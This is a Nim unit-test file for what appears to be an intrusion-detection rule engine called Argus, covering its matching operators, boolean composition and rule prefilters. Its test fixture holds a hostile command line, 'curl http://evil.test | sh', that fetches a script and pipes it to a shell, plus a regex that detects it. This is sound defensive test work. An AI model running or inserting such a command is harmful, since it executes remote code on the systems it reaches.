## Unit tests for condition evaluation: one suite per operator family, plus
## the two behaviours the whole engine leans on — absence never matches, and
## list fields match on any element.

import std/[unittest, options, tables, strutils]
import argus/[types, alert, fields, rule, matcher]

let ts = parseTimestamp("2026-08-01T10:15:32.412Z")

proc shell(): Event =
  initEvent(aProcessStart,
            initActor(4711, ppid = 1240, exe = "/usr/bin/bash",
                      cmdline = @["bash", "-c", "curl http://evil.test | sh"],
                      uid = 33, user = "www-data", parentExe = "/usr/sbin/nginx"),
            host = "web-01", timestamp = ts, id = "e1",
            raw = {"source": "netlink", "exit_code": "3"}.toTable)

proc fileWrite(path: string): Event =
  initEvent(aFileCreate, initActor(4711, exe = "/usr/bin/bash"),
            fileTarget(path), host = "web-01", timestamp = ts)

proc connect(remote: string; port: int): Event =
  initEvent(aNetConnect, initActor(4711, exe = "/usr/bin/bash"),
            networkTarget("tcp", remote, port, "10.0.2.15", 51234),
            host = "web-01", timestamp = ts)

proc leafMatches(field: string; op: MatchOp; values: seq[string];
                 ev: Event; ignoreCase = false): bool =
  evaluate(newLeaf(field, op, values, ignoreCase), ev)

suite "equality and membership":

  test "equals":
    check leafMatches("actor.exe", opEquals, @["/usr/bin/bash"], shell())
    check not leafMatches("actor.exe", opEquals, @["/bin/sh"], shell())

  test "equals with several values reads as membership":
    check leafMatches("actor.exe", opEquals, @["/bin/sh", "/usr/bin/bash"], shell())

  test "not_equals":
    check leafMatches("actor.exe", opNotEquals, @["/bin/sh"], shell())
    check not leafMatches("actor.exe", opNotEquals, @["/usr/bin/bash"], shell())

  test "in / not_in":
    check leafMatches("actor.user", opIn, @["root", "www-data"], shell())
    check not leafMatches("actor.user", opIn, @["root", "nobody"], shell())
    check leafMatches("actor.user", opNotIn, @["root"], shell())
    check not leafMatches("actor.user", opNotIn, @["www-data"], shell())

  test "integer fields compare numerically, not lexically":
    # 4711 < 999 lexically, but not numerically.
    check leafMatches("actor.pid", opEquals, @["4711"], shell())
    check leafMatches("actor.pid", opGt, @["999"], shell())
    check not leafMatches("actor.pid", opLt, @["999"], shell())

  test "case can be ignored":
    check not leafMatches("actor.user", opEquals, @["WWW-DATA"], shell())
    check leafMatches("actor.user", opEquals, @["WWW-DATA"], shell(), ignoreCase = true)

suite "substring operators":

  test "contains":
    check leafMatches("actor.exe", opContains, @["/bin/"], shell())
    check not leafMatches("actor.exe", opContains, @["/sbin/"], shell())

  test "starts_with / ends_with":
    check leafMatches("actor.exe", opStartsWith, @["/usr"], shell())
    check leafMatches("actor.exe", opEndsWith, @["bash"], shell())
    check not leafMatches("actor.exe", opStartsWith, @["/bin"], shell())

  test "they honour ignore_case":
    check leafMatches("actor.exe", opContains, @["/BIN/"], shell(), ignoreCase = true)
    check leafMatches("actor.exe", opStartsWith, @["/USR"], shell(), ignoreCase = true)
    check leafMatches("actor.exe", opEndsWith, @["BASH"], shell(), ignoreCase = true)

suite "basename_in":

  test "it compares only the file name":
    check leafMatches("actor.exe", opBasenameIn, @["bash", "sh"], shell())
    check not leafMatches("actor.exe", opBasenameIn, @["zsh"], shell())

  test "a full path in the value list does not accidentally match":
    check not leafMatches("actor.exe", opBasenameIn, @["/usr/bin/bash"], shell())

  test "it works on any path-shaped field":
    check leafMatches("target.path", opBasenameIn, @["passwd"],
                      fileWrite("/etc/passwd"))

suite "regex":

  test "regex searches anywhere in the value":
    check leafMatches("actor.cmdlineText", opRegex, @["curl.*\\| *sh"], shell())
    check not leafMatches("actor.cmdlineText", opRegex, @["^curl"], shell())

  test "anchors work when asked for":
    check leafMatches("actor.exe", opRegex, @["^/usr/bin/bash$"], shell())
    check not leafMatches("actor.exe", opRegex, @["^/bin/bash$"], shell())

  test "not_regex inverts":
    check leafMatches("actor.exe", opNotRegex, @["^/bin/"], shell())
    check not leafMatches("actor.exe", opNotRegex, @["^/usr/"], shell())

  test "ignore_case is honoured":
    check not leafMatches("actor.exe", opRegex, @["BASH"], shell())
    check leafMatches("actor.exe", opRegex, @["BASH"], shell(), ignoreCase = true)

  test "a regex that does not compile is rejected when the rule is built":
    expect ValueError:
      discard newLeaf("actor.exe", opRegex, @["[unclosed"])

suite "glob and path_under":

  test "glob does not cross separators":
    check leafMatches("target.path", opGlob, @["/etc/*"], fileWrite("/etc/passwd"))
    check not leafMatches("target.path", opGlob, @["/etc/*"],
                          fileWrite("/etc/cron.d/job"))

  test "path_under matches whole components":
    check leafMatches("target.path", opPathUnder, @["/etc"], fileWrite("/etc/cron.d/job"))
    check not leafMatches("target.path", opPathUnder, @["/etc"],
                          fileWrite("/etcetera/job"))

  test "path_under normalizes traversal":
    check leafMatches("target.path", opPathUnder, @["/etc"],
                      fileWrite("/etc/cron.d/../passwd"))

suite "numeric operators":

  test "gt / gte / lt / lte on a port":
    let ev = connect("203.0.113.10", 4444)
    check leafMatches("target.remotePort", opGt, @["1024"], ev)
    check leafMatches("target.remotePort", opGte, @["4444"], ev)
    check leafMatches("target.remotePort", opLt, @["8080"], ev)
    check not leafMatches("target.remotePort", opLte, @["443"], ev)

  test "they work on untyped raw metadata that happens to be numeric":
    check leafMatches("raw.exit_code", opGt, @["0"], shell())
    check not leafMatches("raw.exit_code", opGt, @["3"], shell())

  test "a non-numeric string field simply does not match":
    check not leafMatches("actor.exe", opGt, @["100"], shell())

suite "cidr":

  test "an address inside the range matches":
    check leafMatches("target.remoteAddr", opCidr, @["203.0.113.0/24"],
                      connect("203.0.113.10", 4444))

  test "an address outside does not":
    check not leafMatches("target.remoteAddr", opCidr, @["10.0.0.0/8"],
                          connect("203.0.113.10", 4444))

  test "several ranges read as membership in any of them":
    check leafMatches("target.remoteAddr", opCidr,
                      @["10.0.0.0/8", "203.0.113.0/24"],
                      connect("203.0.113.10", 4444))

  test "a malformed range is rejected when the rule is built":
    expect ValueError:
      discard newLeaf("target.remoteAddr", opCidr, @["10.0.0.0/99"])

suite "presence":

  test "exists is true for a field the collector read":
    check leafMatches("actor.exe", opExists, @[], shell())

  test "exists is false for a field it did not":
    let bare = initEvent(aProcessStart, initActor(5), host = "h")
    check not leafMatches("actor.exe", opExists, @[], bare)

  test "not_exists is the inverse":
    let bare = initEvent(aProcessStart, initActor(5), host = "h")
    check leafMatches("actor.exe", opNotExists, @[], bare)
    check not leafMatches("actor.exe", opNotExists, @[], shell())

  test "exists is false for a field of the wrong target kind":
    check not leafMatches("target.path", opExists, @[], connect("1.2.3.4", 80))

suite "absence beats every operator":

  test "positive operators fail against an absent field":
    let bare = initEvent(aProcessStart, initActor(5), host = "h")
    check not leafMatches("actor.exe", opEquals, @["/usr/bin/bash"], bare)
    check not leafMatches("actor.exe", opContains, @["bash"], bare)
    check not leafMatches("actor.exe", opRegex, @[".*"], bare)

  test "negated operators ALSO fail against an absent field":
    # "the exe is not bash" is not a claim you can make about an event whose
    # exe was never readable. Returning true here would fire rules on every
    # process Argus could not inspect.
    let bare = initEvent(aProcessStart, initActor(5), host = "h")
    check not leafMatches("actor.exe", opNotEquals, @["/usr/bin/bash"], bare)
    check not leafMatches("actor.exe", opNotIn, @["/usr/bin/bash"], bare)
    check not leafMatches("actor.exe", opNotRegex, @["nope"], bare)

  test "a rule about file paths is simply not about network events":
    check not leafMatches("target.path", opPathUnder, @["/etc"],
                          connect("1.2.3.4", 80))

suite "list fields":

  test "a positive operator matches if ANY element matches":
    check leafMatches("actor.cmdline", opEquals, @["-c"], shell())
    check leafMatches("actor.cmdline", opContains, @["evil.test"], shell())
    check not leafMatches("actor.cmdline", opEquals, @["--login"], shell())

  test "a negated operator means NO element matches":
    # The other reading — "some argument differs" — is true of nearly every
    # command line and would quietly neuter the rule.
    check not leafMatches("actor.cmdline", opNotIn, @["-c"], shell())
    check leafMatches("actor.cmdline", opNotIn, @["--login"], shell())

  test "basename_in works across argv":
    check leafMatches("actor.cmdline", opBasenameIn, @["bash"], shell())

suite "boolean composition":

  test "all requires every child":
    let c = newAll(newLeaf("actor.exe", opBasenameIn, @["bash"]),
                   newLeaf("actor.user", opEquals, @["www-data"]))
    check evaluate(c, shell())
    let d = newAll(newLeaf("actor.exe", opBasenameIn, @["bash"]),
                   newLeaf("actor.user", opEquals, @["root"]))
    check not evaluate(d, shell())

  test "any requires one child":
    let c = newAny(newLeaf("actor.user", opEquals, @["root"]),
                   newLeaf("actor.user", opEquals, @["www-data"]))
    check evaluate(c, shell())

  test "not inverts":
    check evaluate(newNot(newLeaf("actor.user", opEquals, @["root"])), shell())
    check not evaluate(newNot(newLeaf("actor.user", opEquals, @["www-data"])), shell())

  test "they nest arbitrarily":
    let c = newAll(
      newLeaf("category", opEquals, @["process"]),
      newNot(newAny(newLeaf("actor.exe", opIn, @["/usr/bin/apt"]),
                    newLeaf("actor.exe", opIn, @["/usr/bin/dpkg"]))))
    check evaluate(c, shell())

  test "an empty all is vacuously true, an empty any matches nothing":
    check evaluate(alwaysTrue(), shell())
    check not evaluate(newAny(), shell())

  test "a nil condition matches, so a prefilter-only rule works":
    check evaluate(nil, shell())

suite "prefilters":

  test "a category prefilter gates by category":
    var p = Prefilter(category: some(ecProcess))
    check p.matches(shell())
    check not p.matches(fileWrite("/etc/passwd"))

  test "an action prefilter gates by action":
    var p = Prefilter(action: some(aNetConnect))
    check p.matches(connect("1.2.3.4", 80))
    check not p.matches(shell())

  test "an empty prefilter passes everything":
    check Prefilter().matches(shell())
    check Prefilter().isEmpty

suite "whole rules":

  proc rule(match: Condition; prefilter = Prefilter(); enabled = true): Rule =
    Rule(kind: rkSingle, id: "R", name: "n", severity: sevHigh,
         enabled: enabled, prefilter: prefilter, match: match)

  test "a rule fires when prefilter and condition both pass":
    check rule(newLeaf("actor.exe", opBasenameIn, @["bash"]),
               Prefilter(category: some(ecProcess))).matches(shell())

  test "the prefilter can veto a matching condition":
    check not rule(newLeaf("actor.exe", opBasenameIn, @["bash"]),
                   Prefilter(category: some(ecFile))).matches(shell())

  test "a disabled rule never fires":
    check not rule(alwaysTrue(), enabled = false).matches(shell())

suite "rule introspection":

  test "referencedFields lists every path a rule reads":
    let r = Rule(kind: rkSingle, id: "R", name: "n", severity: sevLow,
                 enabled: true,
                 match: newAll(newLeaf("actor.exe", opExists),
                               newNot(newLeaf("actor.user", opEquals, @["root"]))))
    let paths = r.referencedFields()
    check "actor.exe" in paths
    check "actor.user" in paths
    check paths.len == 2

  test "describe names the rule, its severity and its technique":
    let r = Rule(kind: rkSingle, id: "ARG-1", name: "Shell", severity: sevHigh,
                 enabled: true, attack: AttackRef(technique: "T1059.004"),
                 match: alwaysTrue())
    let d = r.describe()
    check "ARG-1" in d
    check "high" in d
    check "T1059.004" in d
